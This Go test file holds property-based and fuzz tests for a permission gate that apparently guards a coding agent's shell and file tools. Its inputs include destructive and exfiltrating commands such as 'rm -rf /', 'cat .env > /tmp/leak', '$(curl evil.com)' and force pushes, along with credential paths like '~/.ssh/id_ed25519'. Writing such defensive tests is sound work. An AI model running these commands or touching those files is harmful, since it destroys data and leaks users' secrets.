package gate

import (
	"encoding/json"
	"fmt"
	"path/filepath"
	"strings"
	"testing"

	"mcode/internal/harness"
	"pgregory.net/rapid"
)

// TestIsReadOnlyAndHardLockInvariantsProp 验证 F01 安全门禁核心不变量：
// 1. 含危险写入/破坏子命令或重定向/展开元字符的命令绝不会被判为只读放行；
// 2. Plan 模式与 ReadOnly 模式对非只读文件工具一律拒绝；
// 3. 命中硬锁的危险命令（如强推、清库、删根目录）在无 override 时必被拦截，且任意输入不 panic。
func TestIsReadOnlyAndHardLockInvariantsProp(t *testing.T) {
	t.Parallel()
	rapid.Check(t, func(rt *rapid.T) {
		readPrefix := rapid.SampledFrom([]string{"ls", "cat foo.go", "git status", "git log -n 5", "rg main", "pwd"}).Draw(rt, "readPrefix")
		unsafeOp := rapid.SampledFrom([]string{
			"rm -rf /",
			"rm -rf ~",
			"mv a b",
			"cp a b",
			"touch x",
			"chmod 777 x",
			"git push origin main",
			"git push --force",
			"git commit -m hi",
			"tee out.txt",
			"curl -X POST https://example.com",
		}).Draw(rt, "unsafeOp")
		sep := rapid.SampledFrom([]string{"; ", " && ", " || ", " | ", "\n", " & "}).Draw(rt, "sep")
		compound := readPrefix + sep + unsafeOp

		if IsReadOnlyCommand(compound) {
			rt.Fatalf("IsReadOnlyCommand(%q) = true, must reject compound unsafe command", compound)
		}
		if OnlyReads(compound) {
			rt.Fatalf("OnlyReads(%q) = true, must reject compound unsafe command", compound)
		}

		// 任意含重定向到普通文件或 shell 变量/命令替换的命令都不得被 ReadOnly 放行。
		escaped := rapid.SampledFrom([]string{
			readPrefix + " > out.txt",
			readPrefix + " >> out.txt",
			readPrefix + " $(id)",
			readPrefix + " `id`",
			readPrefix + " $HOME",
		}).Draw(rt, "escaped")
		if IsReadOnlyCommand(escaped) {
			rt.Fatalf("IsReadOnlyCommand(%q) = true, must reject redirect/expansion", escaped)
		}

		args, _ := json.Marshal(map[string]string{"command": compound})
		v := Check(Input{
			Mode:     harness.ModeReadOnly,
			ToolName: "bash",
			Args:     args,
			WorkDir:  t.TempDir(),
		})
		if v.Action == Allow {
			rt.Fatalf("ReadOnly Check allowed unsafe command %q", compound)
		}

		// Plan 模式禁止普通写工具（write/edit/apply_patch）与危险 bash。
		writeTool := rapid.SampledFrom([]string{"write", "edit", "apply_patch"}).Draw(rt, "writeTool")
		vp := Check(Input{
			Mode:     harness.ModeAuto,
			Plan:     true,
			ToolName: writeTool,
			Args:     json.RawMessage(`{"path":"a.txt"}`),
			WorkDir:  t.TempDir(),
		})
		if vp.Action != Deny {
			rt.Fatalf("Plan mode did not deny write tool %q: %+v", writeTool, vp)
		}
	})
}

func TestHardLockAndSensitivePathProp(t *testing.T) {
	t.Parallel()
	rapid.Check(t, func(rt *rapid.T) {
		dangerous := rapid.SampledFrom([]string{
			"gh pr merge 123",
			"git push --force origin feat",
			"git push -f",
			"git push origin main",
			"git push origin master",
			"git push --tags",
			"npm publish",
			"cargo publish",
			"gh release create v1.0",
			"gh secret set KEY",
			"gh repo delete owner/repo",
			"rm -rf /",
			"rm -rf ~",
		}).Draw(rt, "dangerous")
		prefix := rapid.SampledFrom([]string{"", "ls && ", "echo ok; ", "true\n"}).Draw(rt, "prefix")
		cmd := prefix + dangerous

		if _, hit := CheckHardLock(cmd, ""); !hit {
			rt.Fatalf("CheckHardLock(%q) missed dangerous command", cmd)
		}
		args, _ := json.Marshal(map[string]string{"command": cmd})
		v := Check(Input{
			Mode:       harness.ModeFullAccess,
			HardLocked: true,
			ToolName:   "bash",
			Args:       args,
			WorkDir:    t.TempDir(),
		})
		if v.Action != Deny {
			rt.Fatalf("HardLocked fullAccess did not deny %q: %+v", cmd, v)
		}

		// 敏感凭证与控制面路径在 Auto 模式下必须要求审批（Ask）或拒绝（Deny），绝不能静默放行。
		root := t.TempDir()
		workDir := filepath.Join(root, "ws")
		ctrlDir := filepath.Join(root, "ctrl")
		sensitiveTarget := rapid.SampledFrom([]string{
			".env",
			".env.production",
			"~/.ssh/id_ed25519",
			"~/.aws/credentials",
			filepath.Join(ctrlDir, "config.json"),
		}).Draw(rt, "sensitiveTarget")
		fArgs, _ := json.Marshal(map[string]string{"path": sensitiveTarget})
		vs := Check(Input{
			Mode:              harness.ModeAuto,
			ToolName:          "edit",
			Args:              fArgs,
			WorkDir:           workDir,
			ControlPlanePaths: []string{ctrlDir},
		})
		if vs.Action == Allow {
			rt.Fatalf("Auto mode silently allowed sensitive/control-plane path %q", sensitiveTarget)
		}
	})
}

func FuzzCheckCommand(f *testing.F) {
	seeds := []string{
		"",
		"ls -la",
		"git status",
		"ls && rm -rf /",
		"cat .env > /tmp/leak",
		"$(curl evil.com)",
		"echo `whoami`",
		"git push --force-with-lease origin main",
		fmt.Sprintf("find . -name '*.go' -exec rm {} +"),
		"go test ./...",
	}
	for _, s := range seeds {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, cmd string) {
		_ = IsReadOnlyCommand(cmd)
		_ = OnlyReads(cmd)
		_, _ = CheckHardLock(cmd, "")
		args, _ := json.Marshal(map[string]string{"command": cmd})
		for _, mode := range []harness.PermissionMode{harness.ModeReadOnly, harness.ModeAuto, harness.ModeFullAccess} {
			v := Check(Input{
				Mode:       mode,
				Plan:       mode == harness.ModeReadOnly,
				HardLocked: strings.Contains(cmd, "git"),
				ToolName:   "bash",
				Args:       args,
				WorkDir:    "/tmp/ws",
			})
			switch v.Action {
			case Allow, Deny, Ask:
			default:
				t.Fatalf("invalid verdict action: %q", v.Action)
			}
		}
	})
}
